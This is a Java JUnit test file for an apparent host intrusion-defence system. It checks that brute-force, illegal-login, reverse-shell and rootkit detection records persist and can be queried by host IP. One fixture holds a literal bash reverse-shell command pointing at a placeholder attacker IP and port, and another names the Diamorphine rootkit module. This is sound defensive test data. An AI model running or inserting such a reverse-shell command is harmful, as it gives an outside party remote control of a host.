package com.agentstudy.hostdefense.intrusion;

import static org.assertj.core.api.Assertions.assertThat;

import java.time.Instant;

import com.agentstudy.hostdefense.HostDefenseAlertSeverity;
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.orm.jpa.DataJpaTest;
import org.springframework.test.context.TestPropertySource;

/** 使用内存数据库验证五类入侵防御记录均按主机 IP 持久化并可检索。 */
@DataJpaTest
@TestPropertySource(properties = {
        "spring.datasource.url=jdbc:h2:mem:host-defense-test;DB_CLOSE_DELAY=-1",
        "spring.datasource.driver-class-name=org.h2.Driver",
        "spring.datasource.username=sa",
        "spring.datasource.password=",
        "spring.jpa.hibernate.ddl-auto=create-drop"
})
class HostIntrusionRepositoryTests {

    private static final String HOST_IP = "192.0.2.10";

    private static final String OTHER_HOST_IP = "192.0.2.11";

    @Autowired
    private BruteForceAttackRepository bruteForceAttackRepository;

    @Autowired
    private IllegalIpLoginRepository illegalIpLoginRepository;

    @Autowired
    private IllegalAccountLoginRepository illegalAccountLoginRepository;

    @Autowired
    private ReverseShellDetectionRepository reverseShellDetectionRepository;

    @Autowired
    private RootkitDetectionRepository rootkitDetectionRepository;

    /** 确认五类入侵防御记录都能按主机 IP 写入并读取，且时间戳与默认状态正确。 */
    @Test
    void storesEveryIntrusionTypeForHostIp() {
        Instant detectedAt = Instant.parse("2026-12-27T09:00:00Z");

        BruteForceAttack bruteForce = bruteForceAttackRepository.saveAndFlush(new BruteForceAttack(
                HOST_IP, HostDefenseAlertSeverity.HIGH, detectedAt,
                "198.51.100.8", "SSH", 22, "root", 120, null));
        IllegalIpLogin illegalIp = illegalIpLoginRepository.saveAndFlush(new IllegalIpLogin(
                HOST_IP, HostDefenseAlertSeverity.MEDIUM, detectedAt,
                "203.0.113.9", "ops", "PASSWORD", "Unknown region", null));
        IllegalAccountLogin illegalAccount = illegalAccountLoginRepository.saveAndFlush(new IllegalAccountLogin(
                HOST_IP, HostDefenseAlertSeverity.HIGH, detectedAt,
                "guest01", "203.0.113.9", "PASSWORD", "ACCOUNT_NOT_EXIST", null));
        ReverseShellDetection reverseShell = reverseShellDetectionRepository.saveAndFlush(new ReverseShellDetection(
                HOST_IP, HostDefenseAlertSeverity.CRITICAL, detectedAt,
                "bash", 4242, "nginx", "198.51.100.8", 4444, "bash -i >& /dev/tcp/198.51.100.8/4444 0>&1", null));
        RootkitDetection rootkit = rootkitDetectionRepository.saveAndFlush(new RootkitDetection(
                HOST_IP, HostDefenseAlertSeverity.CRITICAL, detectedAt,
                "Diamorphine", "KERNEL_MODULE", "/lib/modules/diamorphine.ko", "diamorphine", null));

        assertThat(bruteForceAttackRepository.findByHostIp(HOST_IP))
                .singleElement()
                .satisfies(record -> {
                    assertThat(record.getId()).isEqualTo(bruteForce.getId());
                    assertThat(record.getAttemptCount()).isEqualTo(120);
                    assertThat(record.getStatus()).isEqualTo(IntrusionStatus.OPEN);
                    assertThat(record.getDetectedAt()).isEqualTo(detectedAt);
                    assertThat(record.getCreatedAt()).isNotNull();
                    assertThat(record.getUpdatedAt()).isNotNull();
                });
        assertThat(illegalIpLoginRepository.findByHostIp(HOST_IP))
                .singleElement()
                .extracting(IllegalIpLogin::getSourceIp)
                .isEqualTo("203.0.113.9");
        assertThat(illegalAccountLoginRepository.findByHostIp(HOST_IP))
                .singleElement()
                .satisfies(record -> {
                    assertThat(record.getId()).isEqualTo(illegalAccount.getId());
                    assertThat(record.getAccountReason()).isEqualTo("ACCOUNT_NOT_EXIST");
                });
        assertThat(reverseShellDetectionRepository.findByHostIp(HOST_IP))
                .singleElement()
                .satisfies(record -> {
                    assertThat(record.getId()).isEqualTo(reverseShell.getId());
                    assertThat(record.getRemotePort()).isEqualTo(4444);
                });
        assertThat(rootkitDetectionRepository.findByHostIp(HOST_IP))
                .singleElement()
                .extracting(RootkitDetection::getKernelModule)
                .isEqualTo("diamorphine");
    }

    /** 确认查询只返回目标主机 IP 的记录，不会混入其他主机的数据。 */
    @Test
    void filtersIntrusionsByHostIp() {
        rootkitDetectionRepository.saveAndFlush(new RootkitDetection(
                OTHER_HOST_IP, HostDefenseAlertSeverity.LOW, null,
                "示例 rootkit", "USERLAND", null, null, null));

        assertThat(rootkitDetectionRepository.findByHostIp(HOST_IP)).isEmpty();
        assertThat(rootkitDetectionRepository.findByHostIp(OTHER_HOST_IP)).hasSize(1);
    }
}